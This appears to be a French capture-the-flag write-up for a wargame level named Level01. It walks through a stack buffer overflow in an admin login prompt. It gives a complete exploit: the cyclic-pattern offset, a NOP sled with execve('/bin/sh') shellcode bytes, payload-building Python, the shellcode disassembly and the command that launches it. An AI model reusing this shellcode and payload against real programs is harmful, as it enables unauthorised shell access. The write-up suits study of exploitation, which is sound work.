# Level01 - Buffer Overflow + Shellcode

## Analyse

```c
#define USERNAME_MAX 256
#define PASSWORD_MAX 100
#define BUFFER_SIZE  64

char a_user_name[USERNAME_MAX];

int verify_user_name(void);
int verify_user_pass(char *password);

int main(void)
{
    char password[BUFFER_SIZE];
    int user_valid;
    int pass_valid;

    // Initialize password buffer to zeros
    memset(password, 0, BUFFER_SIZE);

    puts("********* ADMIN LOGIN PROMPT *********");

    printf("Enter Username: ");
    fgets(a_user_name, USERNAME_MAX, stdin);
    user_valid = verify_user_name();

    if (user_valid == 0) {
        puts("Enter Password: ");
        fgets(password, PASSWORD_MAX, stdin);
        pass_valid = verify_user_pass(password);

        // Always prints "nope" regardless of pass_valid value
        puts("nope, incorrect password...\n");
        return 1;
    } else {
        puts("nope, incorrect username...\n");
        return 1;
    }
}

int verify_user_name(void)
{
    printf("verifying username....\n\n");
    return strncmp(a_user_name, "dat_wil", 7);
}

int verify_user_pass(char *password)
{
    return strncmp(password, "admin", 5);
}
```

Buffer `local_54[64]` + `fgets(local_54, 100, ...)` → **débordement de 100 - 64 = 36 bytes minimum**.

---

## Étape 1 : Trouver l'offset avec cyclic pattern

**Cyclic pattern** : chaîne unique où chaque 4-byte chunk est distinct.

```
AaA0Aa1Aa2Aa3A...Ae5Ae6Ae7Ae8Ae9Af0...
```

**Finding offset** : Le register qui crash contient une valeur unique → `0x37634136`

```
>>> [AaA0Aa1Aa2Aa3A..., trouve 0x37634136 à position 80]
```

**Résultat** : **Offset = 80 bytes**

![alt text](image.png)

---

## Étape 2 : Construire le payload

### Composants

```python
shellcode = "\x90" * 40 + "\x6a\x0b\x58\x99\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\xcd\x80"
```

| Partie                | But             | Détail                                                 |
| --------------------- | --------------- | ------------------------------------------------------ |
| `\x90` × 40           | **Nopsled**     | Instructions no-op pour accepter imprécision d'adresse |
| `\x6a\x0b...\xcd\x80` | **Shellcode**   | `execve("/bin/sh", NULL, NULL)` (21 bytes)             |
| `"A"` × padding       | **Remplissage** | Compléter jusqu'à 80 bytes                             |
| `ret_addr`            | **Return**      | Adresse vers le nopsled (little-endian)                |

### Calcul

- Shellcode = 40 + 21 = **61 bytes**
- Padding = 80 - 61 = **19 bytes** de 'A'
- Ret address = **4 bytes** (little-endian)
- **Total** = 61 + 19 + 4 = **84 bytes** (déborde de 20 bytes dans RBP/RIP)

### Construction

```python
raw_addr = 0xffffde00  # En plein milieu du nopsled

payload = shellcode + "A" * (80 - len(shellcode)) + struct.pack("<I", raw_addr)
```

**Little-endian** (`<I`) : `0xffffde00` → `\x00\xde\xff\xff`

---

## Étape 3 : Comprendre le shellcode

Bytecode x86 pour `execve("/bin/sh", NULL, NULL)` :

```asm
\x6a\x0b          push 11          ; syscall execve = 11
\x58              pop eax          ; eax = 11
\x99              cdq              ; edx = 0 (extension sign)
\x52              push edx         ; push NULL
\x68\x2f\x2f\x73\x68  push "//" + "sh"  (0x68732f2f = "//sh" reversed)
\x68\x2f\x62\x69\x6e  push "/bin"       (0x6e69622f = "/bin" reversed)
\x89\xe3          mov ebx, esp     ; ebx = ptr à "/bin/sh"
\x31\xc9          xor ecx, ecx     ; ecx = 0 (argv)
\xcd\x80          int 0x80         ; syscall
```

Résultat : lance `/bin/sh`

---

## Étape 4 : Exécution

**Important** : Lancer sans env (sinon adresses changent)

```bash
(python /tmp/script.py; cat) | env -i PWD=$PWD /home/users/level01/level01
```

| Partie                  | Rôle                                 |
| ----------------------- | ------------------------------------ |
| `python /tmp/script.py` | Génère le payload                    |
| `env -i PWD=$PWD`       | Lance sans variables d'env           |
| `; cat`                 | Garde le shell ouvert pour interagir |
